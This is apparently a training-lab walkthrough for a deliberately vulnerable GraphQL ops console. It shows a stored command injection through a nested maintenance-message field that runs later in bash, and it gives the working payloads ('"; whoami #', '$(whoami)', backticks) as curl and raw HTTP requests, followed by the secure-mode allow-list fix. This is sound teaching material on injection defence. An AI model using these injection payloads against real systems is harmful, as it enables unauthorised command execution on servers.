# Walkthrough — Ops console GraphQL: a nested input object run later

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`maint-gql-01` (Debian, `bash -c`)

## 1. Get a key and read the input types

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
             --data-binary "$1" "$NX/graphql"; echo; }
   ```

2. Ask the schema how a maintenance request is built:

   ```bash
   gql '{"query":"{ __type(name: \"MaintenanceRequestInput\") { inputFields { name type { name kind ofType { name } } } } }"}'
   ```

   `hostName`, `window: MaintenanceWindowInput!` (`start`, `minutes`) and `notify: MaintenanceNotifyInput!`
   (`channel: MaintenanceChannel!` — an enum: `PAGER`, `EMAIL`, `CHAT` — and `message`). Input objects nest.

## 2. Use the mutations normally

3. Queue a request. Variables keep nested input readable:

   ```bash
   gql '{"query":"mutation($input: MaintenanceRequestInput!) { scheduleMaintenance(input: $input) { id status message } }",
         "variables":{"input":{"hostName":"web-01","window":{"start":"2026-12-12T22:00:00Z","minutes":60},
                               "notify":{"channel":"PAGER","message":"Kernel patching (CHG-4502), drain first"}}}}'
   ```

   `{"data":{"scheduleMaintenance":{"id":503,"status":"queued",…}}}`. A wrong host (`"hostName":"x"`) is
   refused with *Unknown host*, a wrong channel by GraphQL itself — but the message is never questioned.

4. Run the queue:

   ```bash
   gql '{"query":"mutation { runMaintenanceQueue { processed deliveries { id status notification } } }"}'
   ```

   Each delivery's `notification` is the announcement line, e.g.
   `[pager] Maintenance web-01.nexaops.internal 2026-12-12T22:00:00Z (60 min): Kernel patching …` — the
   message sits at the end of a line that a program wrote.

## 3. Execute the objective

5. Queue a message that closes the quotes the announcement puts around it:

   ```bash
   gql '{"query":"mutation($input: MaintenanceRequestInput!) { scheduleMaintenance(input: $input) { id message } }",
         "variables":{"input":{"hostName":"web-01","window":{"start":"2026-12-12T22:00:00Z"},
                               "notify":{"channel":"PAGER","message":"Kernel patching\"; whoami #"}}}}'
   ```

   The request is queued as sent. Nothing has run yet — the lab is not solved.

6. Run the queue:

   ```bash
   gql '{"query":"mutation { runMaintenanceQueue { deliveries { id notification } } }"}'
   ```

   The new delivery's `notification` is `["[pager] Maintenance … (60 min): Kernel patching", "svc-agent"]`: the
   `"` ends the quoted string, `;` starts `whoami`, and `#` comments out the closing quote. `"; whoami; "` works
   too (bash then complains about an empty command), as do `$(whoami)` and `` `whoami` ``.

The two requests as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation { scheduleMaintenance(input: {hostName: \"web-01\", window: {start: \"2026-12-12T22:00:00Z\"}, notify: {channel: PAGER, message: \"Kernel patching\\\"; whoami #\"}}) { id } }"}
```

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation { runMaintenanceQueue { deliveries { id notification } } }"}
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the operation it belongs to. The Academy
marks the lab solved when `maint-gql-01` reports `whoami` inside a `maintenance.run` operation — the later run
of the queue, not the mutation that stored the request — in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Queueing `Kernel patching (CHG-4502), drain first` and running the queue still works.
3. The message `Kernel patching"; whoami #` is refused: `"input.notify.message may only contain letters,
   digits, spaces and . , : / ( ) # @ + _ -"`. A request queued earlier in vulnerable mode is **held** when the
   queue runs, with the same reason, and never reaches a shell.

## Why the fix works

```python
message = str(request.get("message", ""))
if not MESSAGE_RE.fullmatch(message):                 # checked when queued AND when announced
    raise UserError(MESSAGE_MESSAGE)
lines = [f"[{channel}] Maintenance {host} {start} ({minutes} min): {message}"]   # built in Python, no shell
```

Depth in an input object is not a trust boundary: validate every leaf by what it may contain, and validate
stored values again where they are used.
